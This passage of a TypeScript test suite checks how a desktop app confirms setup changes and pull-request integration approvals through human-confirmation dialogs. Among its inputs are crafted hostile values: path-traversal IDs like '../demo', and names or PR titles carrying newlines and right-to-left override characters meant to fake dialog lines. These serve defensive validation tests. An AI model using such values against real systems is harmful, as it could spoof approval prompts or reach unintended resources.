			["a task of a project that follows Global", { scope: "task", scopeId: "lado-task-1" }, () => json(200, { items: [scopeItem({ global: "off", project: "inherit" })] }), "/api/v1/lado/setup/items?taskId=lado-task-1", "Follow the project for task lado-task-1, which turns it off"],
		];
		for (const [name, scope, scopeItems, readPath, line] of cases) {
			const request = { method: "PUT", path: "/api/v1/lado/setup/bindings", body: { itemId: "item-1", ...scope, state: "inherit" } };
			const { changeSetup, calls, dialog } = setup({}, { scopeItems, changePreview: () => json(200, changePreview({ op: "binding", item: setupItem() })) });
			await expect(changeSetup(request), name).resolves.toMatchObject({ status: "changed" });
			expect(dialogOptions(dialog).detail?.split("\n")[1], name).toBe(line);
			expect(calls.map(({ url, init }) => [init.method, url.slice(BASE.length)]), name).toEqual([
				["PUT", "/api/v1/lado/setup/bindings"],
				["GET", readPath],
				["PUT", "/api/v1/lado/setup/bindings"],
			]);
			expectSigned(calls[2]!, "PUT", JSON.stringify(request.body));
		}
		// An item the daemon does not list there is not guessed at.
		const missing = setup({}, { scopeItems: () => json(200, { items: [] }), changePreview: () => json(200, changePreview({ op: "binding", item: setupItem() })) });
		await expect(
			missing.changeSetup({ method: "PUT", path: "/api/v1/lado/setup/bindings", body: { itemId: "item-1", scope: "project", scopeId: "demo", state: "inherit" } }),
		).resolves.toMatchObject({ status: "error", code: UNREADABLE });
		expect(missing.dialog.showMessageBox).not.toHaveBeenCalled();
	});

	it("deletes through a dry run in the query, then signs no body", async () => {
		const path = `${itemsPath}/item-1`;
		const { changeSetup, calls, dialog } = setup({}, { changePreview: () => json(200, changePreview({ op: "delete", item: setupItem() })) });
		await expect(changeSetup({ method: "DELETE", path, body: {} })).resolves.toMatchObject({ status: "changed" });
		expect(calls.map(({ url, init }) => [init.method, url.slice(BASE.length)])).toEqual([
			["DELETE", `${path}?dryRun=true`],
			["DELETE", path],
		]);
		expect(calls[0]!.init.body).toBeUndefined();
		expectSigned(calls[1]!, "DELETE", "");
		expect(dialogOptions(dialog).detail?.split("\n").slice(0, 2)).toEqual(["Claude Code · MCP server · search", "Delete this item"]);
	});

	it("quotes the content it signs and counts the blocking conflicts it adds", async () => {
		const text = `{\n  "PreToolUse": [\n    { "matcher": "Bash", "hooks": [{ "command": "check.sh" }] }\n  ]\n}\u202e${"x".repeat(400)}`;
		const preview = changePreview({
			op: "edit",
			item: setupItem(),
			after: { contentKind: "json", executable: false, files: [], sha256: "f".repeat(64), size: text.length, text },
			conflictsAdded: [
				{ acceptanceId: "", code: "LADO_SETUP_DENIES_AO", contentSha256: "", detail: "", details: {}, itemId: "item-1", path: "", severity: "blocking" },
				{ acceptanceId: "", code: "LADO_SETUP_DENIES_GIT", contentSha256: "", detail: "", details: {}, itemId: "item-1", path: "", severity: "warning" },
			],
		});
		const { changeSetup, dialog } = setup({}, { changePreview: () => json(200, preview) });
		await changeSetup({ method: "PATCH", path: `${itemsPath}/item-1`, body: { baseVersion: 2, content: { PreToolUse: [] } } });
		const [, , content, blocking] = dialogOptions(dialog).detail?.split("\n\n") ?? [];
		const quoted = `{ "PreToolUse": [ { "matcher": "Bash", "hooks": [{ "command": "check.sh" }] } ] } ${"x".repeat(400)}`;
		// One line of the daemon's own content, without the direction override, cut at 300 characters.
		expect(content).toBe(`Content: ${quoted.slice(0, 300)}…`);
		expect(blocking).toBe("Blocking conflicts this change adds: 1. LADO tasks stay blocked until you turn off or fix the items that cause them.");
	});

	it("gives a sent change whose answer it cannot read a code", async () => {
		const { changeSetup } = setup({}, { change: () => json(200, { applied: false }) });
		await expect(changeSetup(create)).resolves.toEqual({
			status: "error",
			code: UNREADABLE,
			message: "The change was sent, but the AO daemon's answer could not be read.",
		});
	});

	it("refuses a request that is not a change it confirms, before asking the daemon", async () => {
		const binding = { itemId: "item-1", scope: "global", state: "on" };
		for (const input of [
			null,
			{},
			{ ...create, method: "PUT" },
			{ ...create, path: "/api/v1/lado/setup/items/../rules" },
			{ ...create, path: "/api/v1/lado/rules" },
			{ ...create, body: undefined },
			{ ...create, body: { ...create.body, dryRun: false } },
			{ ...create, body: { ...create.body, extra: true } },
			{ ...create, body: { ...create.body, tool: "cursor" } },
			{ ...create, body: { ...create.body, kind: "plugin" } },
			{ ...create, body: { ...create.body, name: "" } },
			{ ...create, body: { tool: "claude-code", kind: "mcp_server", name: "search" } },
			{ method: "PATCH", path: `${itemsPath}/item-1`, body: { baseVersion: 0, content: "text" } },
			{ method: "PATCH", path: `${itemsPath}/item 1`, body: { baseVersion: 2, content: "text" } },
			{ method: "DELETE", path: `${itemsPath}/item-1`, body: { dryRun: true } },
			{ method: "DELETE", path: `${itemsPath}/item-1/drift`, body: {} },
			{ method: "PUT", path: "/api/v1/lado/setup/bindings", body: { ...binding, state: "force_on" } },
			{ method: "PUT", path: "/api/v1/lado/setup/bindings", body: { ...binding, state: "inherit" } },
			{ method: "PUT", path: "/api/v1/lado/setup/bindings", body: { ...binding, scopeId: "demo" } },
			{ method: "PUT", path: "/api/v1/lado/setup/bindings", body: { ...binding, scope: "project", scopeId: "demo", state: "on" } },
			{ method: "PUT", path: "/api/v1/lado/setup/bindings", body: { ...binding, scope: "task", scopeId: "", state: "inherit" } },
			{ method: "PUT", path: "/api/v1/lado/setup/bindings", body: { ...binding, scope: "project", scopeId: "../demo", state: "force_on" } },
			{ method: "PUT", path: "/api/v1/lado/setup/bindings", body: { ...binding, itemId: "../item" } },
			{ method: "POST", path: `${itemsPath}/item-1/drift`, body: { action: "revert" } },
			{ method: "POST", path: `${itemsPath}/item-1/drift`, body: { action: "keep", sha256: "D".repeat(64) } },
			{ method: "POST", path: "/api/v1/lado/setup/conflicts/acceptances", body: { itemId: "item-1", code: "LADO_SETUP_DENIES_GIT", scope: "global" } },
		]) {
			const { changeSetup, dialog, fetch } = setup();
			await expect(changeSetup(input), JSON.stringify(input)).resolves.toMatchObject({
				status: "error",
				code: "LADO_SETUP_CHANGE_INVALID",
			});
			expect(fetch).not.toHaveBeenCalled();
			expect(dialog.showMessageBox).not.toHaveBeenCalled();
		}
		const untrusted = setup();
		await expect(untrusted.changeSetup(create, { id: 99 })).resolves.toMatchObject({ code: "LADO_PRESENCE_UNTRUSTED_SENDER" });
		expect(untrusted.fetch).not.toHaveBeenCalled();
	});

	it("does not ask about a preview of another item or another change", async () => {
		const edit = { method: "PATCH", path: `${itemsPath}/item-1`, body: { baseVersion: 2, content: "text" } };
		const unreadable: [string, Record<string, unknown>, Route, string | undefined][] = [
			["another item", edit, () => json(200, changePreview({ op: "edit", item: setupItem({ id: "item-2" }) })), UNREADABLE],
			["another name", create, () => json(200, changePreview({ item: setupItem({ id: "", name: "other" }) })), UNREADABLE],
			["another op", create, () => json(200, changePreview({ op: "edit" })), UNREADABLE],
			["an applied change", create, () => json(200, changePreview({ applied: true })), UNREADABLE],
			["no change hash", create, () => json(200, changePreview({ changeSha256: "" })), UNREADABLE],
			[
				"a refused change",
				edit,
				() => json(409, { error: "conflict", code: "LADO_SETUP_FOLDER_ITEM", message: "This item is a folder.", details: { name: "review" } }),
				"LADO_SETUP_FOLDER_ITEM",
			],
		];
		for (const [name, request, changePreviewRoute, code] of unreadable) {
			const { changeSetup, calls, dialog } = setup({}, { changePreview: changePreviewRoute });
			const result = await changeSetup(request);
			expect(result, name).toMatchObject({ status: "error" });
			expect(result.status === "error" ? result.code : "", name).toBe(code);
			expect(dialog.showMessageBox, name).not.toHaveBeenCalled();
			expect(calls, name).toHaveLength(1);
		}
	});

	it("sends nothing when the human cancels", async () => {
		const { changeSetup, calls, dialog } = setup();
		dialog.showMessageBox.mockResolvedValueOnce({ response: 0, checkboxChecked: false });
		await expect(changeSetup(create)).resolves.toEqual({ status: "cancelled" });
		expect(calls).toHaveLength(1);
	});

	it("makes a change that needs no confirmation without asking or signing", async () => {
		const { changeSetup, calls, dialog } = setup({}, { changePreview: () => json(200, changePreview({ needsPresence: false })) });
		await expect(changeSetup(create)).resolves.toMatchObject({ status: "changed" });
		expect(dialog.showMessageBox).not.toHaveBeenCalled();
		expectUnsigned(calls[1]!, "POST", createBody);
	});

	it("returns the daemon's refusal of the change", async () => {
		const { changeSetup } = setup({}, {
			change: () =>
				json(403, { error: "forbidden", code: "LADO_PRESENCE_EXPIRED", message: "The confirmation expired.", details: { op: "create" } }),
		});
		await expect(changeSetup(create)).resolves.toEqual({
			status: "error",
			code: "LADO_PRESENCE_EXPIRED",
			message: "The confirmation expired.",
			details: { op: "create" },
		});
	});

	it("words the change from main's catalog in every language", async () => {
		for (const locale of ["en", "zh-CN", "ja", "ko", "es", "fr", "de", "pt-BR"] as const) {
			const { changeSetup, dialog } = setup({ locale: () => locale });
			await changeSetup(create);
			const catalog = trayCatalogs[locale];
			expect(dialogOptions(dialog), locale).toMatchObject({
				message: catalog["lado.presence.setupChangeTitle"],
				buttons: [catalog["lado.presence.cancel"], catalog["lado.presence.change"]],
				detail: catalog["lado.presence.setupChangeDetail"]
					.replace("{{item}}", `Claude Code · ${catalog["lado.setup.kind.mcpServer"]} · search`)
					.replace("{{change}}", catalog["lado.presence.setupChangeCreate"])
					.replace("{{sha}}", "777777777777"),
			});
		}
	});

	it("keeps an item name from faking the dialog's lines", async () => {
		const preview = changePreview({ op: "edit", item: setupItem({ name: "search\nTurn on at Global‮" }) });
		const { changeSetup, dialog } = setup({}, { changePreview: () => json(200, preview) });
		await changeSetup({ method: "PATCH", path: `${itemsPath}/item-1`, body: { baseVersion: 2, content: "text" } });
		expect(dialogOptions(dialog).detail?.split("\n").slice(0, 2)).toEqual([
			"Claude Code · MCP server · search Turn on at Global",
			"New version",
		]);
	});
});

// LADO fork: approving a head's integration lets its pull request merge
// (docs/LJY-PRD/TDD.md §7.1), so only the human may do it.
describe("approving an integration", () => {
	const executionPath = "/api/v1/lado/executions/demo-7";
	const approvePath = `${executionPath}/integration-approve`;
	const previewBody = JSON.stringify({ prUrl: PR_URL, headSha: HEAD, dryRun: true });

	it("reads the run and its dry run itself, confirms, then signs what the dry run verified", async () => {
		const { approveIntegration, calls, dialog, window } = setup();
		// The renderer cannot name the head, the hash or what it acknowledges.
		const result = await approveIntegration({ sessionId: "demo-7", headSha: "0".repeat(40), acknowledge: [] });

		expect(result).toEqual({ status: "approved", integration: integrationApproved });
		expect(dialog.showMessageBox).toHaveBeenCalledWith(
			window,
			expect.objectContaining({
				type: "question",
				message: "Approve the integration of PR #7 into main?",
				buttons: ["Cancel", "Approve integration"],
				defaultId: 0,
				cancelId: 0,
			}),
		);
		expect(dialogOptions(dialog).detail).toBe(
			[
				"Task: Fix the flaky login test",
				"Head: 1234567890ab",
				"Passed: 3 of 6 verification items",
				"Commit messages LADO could not judge (1): abcdef1 update",
				"Changed outside the plan (4): docs/a.md, docs/b.md, src/c.ts, …",
				// The parts by the words the app shows them with (U1 of #15).
				"The base branch's rules lack (2): Pull requests required, lado/integration required",
				"",
				"On approval, LADO posts the lado/integration status on this head; LADO itself never merges. " +
					"This repository is not protected: LADO only detects a merge without approval.",
			].join("\n"),
		);
		expect(calls.map(({ url, init }) => [init.method, url])).toEqual([
			["GET", `${BASE}${executionPath}`],
			["POST", `${BASE}${approvePath}`],
			["GET", `${BASE}${executionPath}/skill-use`],
			["POST", `${BASE}${approvePath}`],
		]);
		// The dry run needs no proof; the approval signs the dry run's values.
		expectUnsigned(calls[1]!, "POST", previewBody);
		expectSigned(
			calls[3]!,
			"POST",
			JSON.stringify({ prUrl: PR_URL, headSha: HEAD, verificationSha256: VERIFY_SHA, acknowledge: confirmCodes }),
		);
	});

	it("names each thing to confirm with its count and examples, each line cleaned", async () => {
		const items: VerifyItem[] = [
			{ kind: "commands", outcome: "confirm", code: "no_tests", details: { runs: [] } },
			{
				kind: "commit_messages",
				outcome: "confirm",
				code: "commit_messages_unclear",
				details: { commits: [], prTitle: { text: "wip\nApprove: yes", result: "unclear" } },
			},
			{
				kind: "base_branch",
				outcome: "confirm",
				code: "base_moved",
				details: {
					branch: "main",
					moved: [{ selector: "main@{0}", commit: "c".repeat(40), subject: "reset to‮origin" }],
				},
			},
			{ kind: "protection", outcome: "confirm", code: "unprotected_gitlab", details: { provider: "gitlab", branch: "main" } },
			{ kind: "review", outcome: "confirm", code: "review_inconclusive", details: { rounds: 3 } },
		];
		const codes = ["base_moved", "commit_messages_unclear", "no_tests", "review_inconclusive", "unprotected_gitlab"];
		const { approveIntegration, calls, dialog } = setup({}, { integrationPreview: () => json(200, integrationPreview({ items, confirm: codes })) });
		await approveIntegration({ sessionId: "demo-7" });
		expect(dialogOptions(dialog).detail).toBe(
			[
				"Task: Fix the flaky login test",
				"Head: 1234567890ab",
				"Passed: 0 of 5 verification items",
				"No check command and no required check tested this head.",
				"Commit messages LADO could not judge (1): PR title: wip Approve: yes",
				"The local base branch moved where the remote did not (1): ccccccc reset to origin",
				"LADO does not read GitLab's branch protection.",
				"The review reached no conclusion in 3 rounds.",
				"",
				// GitLab gets no status.
				"This repository is not protected: LADO only detects a merge without approval.",
			].join("\n"),
		);
		expect(JSON.parse(String(calls[3]!.init.body)).acknowledge).toEqual(codes);
	});

	// #106: parts merged without their reviewer's approval, by part and state.
	it("names the parts merged without their reviewer's approval, in the developer's language", async () => {
		const items: VerifyItem[] = [
			{
				kind: "review",
				outcome: "confirm",
				code: "part_review_unapproved",
				details: {
					boundary: true,
					parts: [
						{ part: "core", round: 1, state: "approved" },
						{ part: "queue", round: 3, state: "handed_off" },
						{ part: "gate\nApprove: yes", round: 1, state: "failed" },
					],
				},
			},
		];
		const codes = ["part_review_unapproved"];
		const preview = () => json(200, integrationPreview({ items, confirm: codes }));
		const { approveIntegration, calls, dialog } = setup({}, { integrationPreview: preview });
		await approveIntegration({ sessionId: "demo-7" });
		expect(dialogOptions(dialog).detail).toContain(
			"Parts merged without their reviewer's approval (2): queue (Handed to integration), gate Approve: yes (Review failed)",
		);
		expect(JSON.parse(String(calls[3]!.init.body)).acknowledge).toEqual(codes);

		const ko = setup({ locale: () => "ko" }, { integrationPreview: preview });
		await ko.approveIntegration({ sessionId: "demo-7" });
		expect(dialogOptions(ko.dialog).detail).toContain("리뷰 승인 없이 병합된 파트 (2): queue (통합 워커에게 넘김), gate Approve: yes (리뷰 실패)");
	});

	it("does not ask while LADO still verifies the head or a check on it failed", async () => {
		const items: VerifyItem[] = [
			{ kind: "required_checks", outcome: "fail", code: "checks_failed", details: { checks: [] } },
			{ kind: "commands", outcome: "wait", code: "commands_running", details: { runs: [] } },
			{ kind: "review", outcome: "wait", code: "review_pending", details: {} },
		];
		const { approveIntegration, calls, dialog } = setup({}, { integrationPreview: () => json(200, integrationPreview({ outcome: "fail", items, confirm: [] })) });
		await expect(approveIntegration({ sessionId: "demo-7" })).resolves.toMatchObject({
			status: "error",
			code: "LADO_INTEGRATION_NOT_READY",
			details: { reasons: ["checks_failed", "commands_running", "review_pending"] },
		});
		expect(dialog.showMessageBox).not.toHaveBeenCalled();
		expect(calls.map(({ init }) => init.method)).toEqual(["GET", "POST"]);
	});

	it("does not ask about a run without an open pull request, a head LADO has not seen or one approved already", async () => {
		const cases: [Partial<ExecutionResponse>, string][] = [
			[{ pr: undefined }, "LADO_EXECUTION_NO_PR"],
			[{ pr: { closed: false, merged: true, number: 7, url: PR_URL, headSha: HEAD } }, "LADO_EXECUTION_NO_PR"],
			[{ pr: { closed: true, merged: false, number: 7, url: PR_URL, headSha: HEAD } }, "LADO_EXECUTION_NO_PR"],
			[{ pr: { closed: false, merged: false, number: 7, url: PR_URL } }, "LADO_INTEGRATION_NOT_READY"],
			[{ integration: integrationApproved.approval }, "LADO_INTEGRATION_ALREADY_APPROVED"],
		];
		for (const [overrides, code] of cases) {
			const { approveIntegration, calls, dialog } = setup({}, { execution: () => json(200, executionResponse(overrides)) });
			await expect(approveIntegration({ sessionId: "demo-7" }), code).resolves.toMatchObject({ status: "error", code });
			expect(dialog.showMessageBox).not.toHaveBeenCalled();
			expect(calls.map(({ init }) => init.method)).toEqual(["GET"]);
		}
	});

	it("sends nothing when the human cancels", async () => {
		const { approveIntegration, calls, dialog } = setup();
		dialog.showMessageBox.mockResolvedValueOnce({ response: 0, checkboxChecked: false });
		await expect(approveIntegration({ sessionId: "demo-7" })).resolves.toEqual({ status: "cancelled" });
		// Only the reads and the dry run, which needs no proof.
		expect(calls.map(({ init }) => init.method)).toEqual(["GET", "POST", "GET"]);
		expectUnsigned(calls[1]!, "POST", previewBody);
	});

	it("refuses an untrusted sender and an invalid session id", async () => {
		for (const [input, sender, code] of [
			[{ sessionId: "demo-7" }, { id: 99 }, "LADO_PRESENCE_UNTRUSTED_SENDER"],
			[{ sessionId: "../demo" }, undefined, "LADO_SESSION_ID_INVALID"],
			[{ sessionId: "" }, undefined, "LADO_SESSION_ID_INVALID"],
			[null, undefined, "LADO_SESSION_ID_INVALID"],
		] as const) {
			const { approveIntegration, dialog, fetch } = setup();
			await expect(approveIntegration(input, sender ?? undefined), code).resolves.toMatchObject({ status: "error", code });
			expect(fetch).not.toHaveBeenCalled();
			expect(dialog.showMessageBox).not.toHaveBeenCalled();
		}
	});

	it("does not ask about a dry run of another head and returns the daemon's refusals", async () => {
		const other = setup({}, { integrationPreview: () => json(200, integrationPreview({ headSha: "e".repeat(40) })) });
		await expect(other.approveIntegration({ sessionId: "demo-7" })).resolves.toMatchObject({ status: "error", code: UNREADABLE });
		expect(other.dialog.showMessageBox).not.toHaveBeenCalled();

		const moved = {
			error: "conflict",
			code: "LADO_INTEGRATION_HEAD_CHANGED",
			message: "The pull request has a new head.",
			details: { headSha: HEAD, currentHeadSha: "e".repeat(40) },
		};
		const refusedPreview = setup({}, { integrationPreview: () => json(409, moved) });
		await expect(refusedPreview.approveIntegration({ sessionId: "demo-7" })).resolves.toEqual({
			status: "error",
			code: moved.code,
			message: moved.message,
			details: moved.details,
		});
		expect(refusedPreview.dialog.showMessageBox).not.toHaveBeenCalled();

		const changed = { error: "conflict", code: "LADO_VERIFICATION_CHANGED", message: "The verification changed." };
		const refused = setup({}, { integration: () => json(409, changed) });
		await expect(refused.approveIntegration({ sessionId: "demo-7" })).resolves.toEqual({
			status: "error",
			code: changed.code,
			message: changed.message,
		});
	});

	// Review fixes of #15: rules LADO could not read may protect the branch
	// (U4), a check from one app only cannot be LADO's (Q3), and a deleted
	// local base branch is named (V7).
	it("words protection and the base branch as they stand", async () => {
		const withItem = (item: VerifyItem) => confirmItems.map((other) => (other.kind === item.kind ? item : other));
		const detailOf = async (items: VerifyItem[], confirm: string[]) => {
			const { approveIntegration, dialog } = setup({}, { integrationPreview: () => json(200, integrationPreview({ items, confirm })) });
			await approveIntegration({ sessionId: "demo-7" });
			return dialogOptions(dialog).detail ?? "";
		};
		const unknown = await detailOf(
			withItem({
				kind: "protection",
				outcome: "confirm",
				code: "protection_unknown",
				details: { provider: "github", repo: "acme/demo", branch: "main", missing: [], errorClass: "http_502", error: "the host answered 502" },
			}),
			["commit_messages_unclear", "outside_plan", "protection_unknown"],
		);
		expect(unknown).toContain("LADO could not read the base branch's rules: the host answered 502");
		expect(unknown).not.toContain("This repository is not protected");

		const appBound = await detailOf(
			withItem({
				kind: "protection",
				outcome: "confirm",
				code: "unprotected",
				details: { provider: "github", repo: "acme/demo", branch: "main", missing: ["required_status_checks:lado/integration:any_source"] },
			}),
			confirmCodes,
		);
		expect(appBound).toContain("The base branch's rules lack (1): lado/integration from any source");
		expect(appBound).toContain("set the check's source to “Any source”");
		expect(appBound).toContain("This repository is not protected");

		const deleted = await detailOf(
			withItem({
				kind: "base_branch",
				outcome: "confirm",
				code: "base_deleted",
				details: { branch: "main", remote: "origin", moved: [], alreadyOnBase: false, dispatchCommit: "c".repeat(40), deleted: true },
			}),
			["base_deleted", ...confirmCodes],
		);
		expect(deleted).toContain("The local main was at ccccccc when the run started and is gone now.");

		const advanced = await detailOf(
			withItem({
				kind: "base_branch",
				outcome: "confirm",
				code: "base_advanced",
				details: { branch: "main", remote: "origin", moved: [], alreadyOnBase: false, advanced: true, advancedTip: "e".repeat(40) },
			}),
			["base_advanced", ...confirmCodes],
		);
		expect(advanced).toContain("The remote main moved to eeeeeee after this head branched off; no files overlap.");

		// The PR is in another repository than its issue (#59): the line has
		// its own words, not the fallback that names an unknown code.
		const notDefault = await detailOf(
			withItem({
				kind: "base_branch",
				outcome: "confirm",
				code: "base_not_default",
				details: { branch: "develop", remote: "origin", moved: [], alreadyOnBase: false, defaultBranch: "main", dispatchBranch: "master" },
			}),
			["base_not_default", ...confirmCodes],
		);
		expect(notDefault).toContain(
			"The PR targets develop and the run started from master, but the default branch of the PR's repository is main.",
		);
		expect(notDefault).not.toContain("Also to confirm");
	});

	// A rule that blocked the pull request again after its fix requests is
	// the developer's to confirm (#124), in its own words.
	it("names a rule handed to the developer after its block limit (#124)", async () => {
		const items = confirmItems.map((item) =>
			item.kind === "commit_messages"
				? ({
						kind: "commit_messages",
						outcome: "confirm",
						code: "rule_block_limit",
						details: {
							commits: [{ sha: "abcdef1234567890abcdef1234567890abcdef12", subject: "update", result: "not_korean" }],
							prTitle: { text: "fix: 로그인 테스트", result: "ok" },
							blockLimit: 2,
						},
					} as VerifyItem)
				: item,
		);
		const { approveIntegration, dialog } = setup(
			{},
			{ integrationPreview: () => json(200, integrationPreview({ items, confirm: ["rule_block_limit", "outside_plan", "unprotected"] })) },
		);
		await approveIntegration({ sessionId: "demo-7" });
		const detail = dialogOptions(dialog).detail ?? "";
		expect(detail).toContain(
			"A rule blocked this pull request again after 2 fix requests, so LADO handed it to you instead of asking the worker again.",
		);
		expect(detail).not.toContain("Also to confirm");
		expect(detail).not.toMatch(/\{\{|\}\}/);
	});

	it("names a GitLab branch's missing parts and says LADO posts its status there too (#21)", async () => {
		const withItem = (item: VerifyItem) => confirmItems.map((other) => (other.kind === item.kind ? item : other));
		const missing = ["protected_branch", "pipeline_must_succeed", "skipped_pipeline", "integration_status"];
		const { approveIntegration, dialog } = setup(
			{},
			{
				integrationPreview: () =>
					json(
						200,
						integrationPreview({
							items: withItem({
								kind: "protection",
								outcome: "confirm",
								code: "unprotected",
								details: { provider: "gitlab", repo: "group/app", branch: "main", missing },
							}),
							confirm: confirmCodes,
						}),
					),
			},
		);
		await approveIntegration({ sessionId: "demo-7" });
		const detail = dialogOptions(dialog).detail ?? "";
		expect(detail).toContain(
			"The base branch's rules lack (4): Protected branch, Pipelines must succeed, Skipped pipelines not counted as successful, …",
		);
		expect(detail).toContain("On approval, LADO posts the lado/integration status on this head");
		expect(detail).toContain("This repository is not protected");

		// The other two parts read in the app's words too, in every language.
		for (const locale of ["en", "ko", "ja", "zh-CN", "es", "fr", "de", "pt-BR"] as const) {
			const one = setup(
				{ locale: () => locale },
				{
					integrationPreview: () =>
						json(
							200,
							integrationPreview({
								items: withItem({
									kind: "protection",
									outcome: "confirm",
									code: "unprotected",
									details: { provider: "gitlab", repo: "group/app", branch: "main", missing: ["push_access", "force_push"] },
								}),
								confirm: confirmCodes,
							}),
						),
				},
			);
			await one.approveIntegration({ sessionId: "demo-7" });
			const words = dialogOptions(one.dialog).detail ?? "";
			expect(words, locale).toContain(trayCatalogs[locale]["lado.protection.part.pushAccess"]);
			expect(words, locale).toContain(trayCatalogs[locale]["lado.protection.part.forcePush"]);
			expect(words, locale).not.toContain("push_access");
		}
	});

	it("keeps a record from before #21, whose GitLab protection is unprotected_gitlab, without the status line", async () => {
		const withItem = (item: VerifyItem) => confirmItems.map((other) => (other.kind === item.kind ? item : other));
		const { approveIntegration, dialog } = setup(
			{},
			{
				integrationPreview: () =>
					json(
						200,
						integrationPreview({
							items: withItem({ kind: "protection", outcome: "confirm", code: "unprotected_gitlab", details: { provider: "gitlab", branch: "main" } }),
							confirm: ["unprotected_gitlab", ...confirmCodes.filter((code) => code !== "unprotected")],
						}),
					),
			},
		);
		await approveIntegration({ sessionId: "demo-7" });
		const detail = dialogOptions(dialog).detail ?? "";
		expect(detail).toContain("LADO does not read GitLab's branch protection.");
		expect(detail).not.toContain("LADO posts the lado/integration status");
		expect(detail).toContain("This repository is not protected");
	});

	it("words the confirmation from main's catalog in the current language", async () => {
		const { approveIntegration, dialog } = setup({ locale: () => "ko" });
		await approveIntegration({ sessionId: "demo-7" });
		const ko = trayCatalogs.ko;
		const options = dialogOptions(dialog);
		expect(options.message).toBe(ko["lado.presence.integration.title"].replace("{{number}}", "7").replace("{{branch}}", "main"));
		expect(options.buttons).toEqual([ko["lado.presence.cancel"], ko["lado.presence.integration.approve"]]);
		expect(options.detail?.split("\n")[0]).toBe(ko["lado.presence.integration.task"].replace("{{task}}", "Fix the flaky login test"));
		expect(options.detail).toContain(ko["lado.presence.integration.nextUnprotected"]);
	});
});

// A workspace task with a pull request in each of several repositories
// approves them together (#64).
describe("approving a task's pull requests together", () => {
	type TrackedPR = components["schemas"]["LadoExecutionTrackedPRResponse"];
	type PRAnswer = components["schemas"]["LadoIntegrationApprovePRResponse"];
	const executionPath = "/api/v1/lado/executions/demo-7";
	const approvePath = `${executionPath}/integration-approve`;
	const BACK_URL = "https://github.com/acme/back/pull/3";
	const FRONT_URL = "https://github.com/acme/front/pull/5";
	const BACK_HEAD = "b".repeat(40);
	const FRONT_HEAD = "c".repeat(40);
	const BACK_SHA = "1".repeat(64);
	const FRONT_SHA = "2".repeat(64);

	function tracked(overrides: Partial<TrackedPR> & Pick<TrackedPR, "url" | "repo" | "position" | "number">): TrackedPR {
		return {
			closed: false,
			merged: false,
			settled: false,
			state: "integration_pending",
			targetBranch: "main",
			integration: { headApproved: false },
			...overrides,
		};
	}
	const back = tracked({ url: BACK_URL, repo: "back", position: 0, number: 3, headSha: BACK_HEAD });
	const front = tracked({ url: FRONT_URL, repo: "front", position: 1, number: 5, headSha: FRONT_HEAD });
	// The daemon lists them in merge order; main does not rely on it.
	const execution = (prs: TrackedPR[] = [front, back]) =>
		executionResponse({
			pr: { closed: false, headSha: BACK_HEAD, merged: false, number: 3, targetBranch: "main", url: BACK_URL },
			trackedPrs: prs,
			prRepos: ["back", "front"],
		});

	function answer(prUrl: string, headSha: string, sum: string, overrides: Partial<PRAnswer> = {}): PRAnswer {
		const preview = integrationPreview({ headSha });
		return {
			prUrl,
			confirm: confirmCodes,
			verification: { ...preview.verification, prUrl, sha256: sum },
			verificationSha256: sum,
			...overrides,
		};
	}
	const approval = (headSha: string, sum: string) => ({ ...integrationApproved.approval!, headSha, verificationSha256: sum });
	const answers = (prs: PRAnswer[]) => json(200, { ...integrationPreview(), prs });

	it("sends one dry run, lists every open PR in one confirmation, then signs one request naming each head", async () => {
		const approved = {
			...integrationApproved,
			prs: [
				answer(BACK_URL, BACK_HEAD, BACK_SHA, { approval: approval(BACK_HEAD, BACK_SHA) }),
				answer(FRONT_URL, FRONT_HEAD, FRONT_SHA, { approval: approval(FRONT_HEAD, FRONT_SHA) }),
			],
		};
		const { approveIntegration, calls, dialog } = setup(
			{},
			{
				execution: () => json(200, execution()),
				integrationPreview: () => answers([answer(FRONT_URL, FRONT_HEAD, FRONT_SHA), answer(BACK_URL, BACK_HEAD, BACK_SHA)]),
				integration: () => json(200, approved),
			},
		);

		await expect(approveIntegration({ sessionId: "demo-7" })).resolves.toEqual({ status: "approved", integration: approved });
		expect(calls.map(({ url, init }) => [init.method, url])).toEqual([
			["GET", `${BASE}${executionPath}`],
			["POST", `${BASE}${approvePath}`],
			["GET", `${BASE}${executionPath}/skill-use`],
			["POST", `${BASE}${approvePath}`],
		]);
		expectUnsigned(
			calls[1]!,
			"POST",
			JSON.stringify({ prs: [{ prUrl: BACK_URL, headSha: BACK_HEAD }, { prUrl: FRONT_URL, headSha: FRONT_HEAD }], dryRun: true }),
		);
		expect(dialogOptions(dialog).message).toBe("Approve the integration of this task's 2 pull requests?");
		const blocks = dialogOptions(dialog).detail?.split("\n\n") ?? [];
		expect(blocks[0]).toBe("Task: Fix the flaky login test");
		expect(blocks[1]?.split("\n").slice(0, 3)).toEqual(["PR #3 in back into main", "Head: bbbbbbbbbbbb", "Passed: 3 of 6 verification items"]);
		expect(blocks[2]?.split("\n").slice(0, 2)).toEqual(["PR #5 in front into main", "Head: cccccccccccc"]);
		expect(blocks[3]).toBe(
			"On approval, LADO posts the lado/integration status on each head; LADO itself never merges. Merge them in the order listed. " +
				"Some of these repositories are not protected: LADO only detects a merge without approval there.",
		);
		// One proof over the bytes that name both heads, in merge order.
		expectSigned(
			calls[3]!,
			"POST",
			JSON.stringify({
				prs: [
					{ prUrl: BACK_URL, headSha: BACK_HEAD, verificationSha256: BACK_SHA, acknowledge: confirmCodes },
					{ prUrl: FRONT_URL, headSha: FRONT_HEAD, verificationSha256: FRONT_SHA, acknowledge: confirmCodes },
				],
			}),
		);
	});

	// LADO fork (#236): the run's skill line goes once with the task, not
	// with each pull request.
	it("puts the run's one skill line with the task, not under each PR", async () => {
		const { approveIntegration, dialog } = setup(
			{},
			{
				execution: () => json(200, execution()),
				integrationPreview: () => answers([answer(BACK_URL, BACK_HEAD, BACK_SHA), answer(FRONT_URL, FRONT_HEAD, FRONT_SHA)]),
				integration: () =>
					json(200, {
						...integrationApproved,
						prs: [
							answer(BACK_URL, BACK_HEAD, BACK_SHA, { approval: approval(BACK_HEAD, BACK_SHA) }),
							answer(FRONT_URL, FRONT_HEAD, FRONT_SHA, { approval: approval(FRONT_HEAD, FRONT_SHA) }),
						],
					}),
				skillUse: () =>
					json(200, {
						sessions: [
							{ sessionId: "demo-8", role: "part", partId: "back", skills: [{ name: "verify", state: "not_read" }], extra: [] },
							{ sessionId: "demo-9", role: "part", partId: "front", skills: [{ name: "ao-desktop-dev", state: "unconfirmed" }], extra: [] },
						],
					}),
			},
		);
		await expect(approveIntegration({ sessionId: "demo-7" })).resolves.toMatchObject({ status: "approved" });
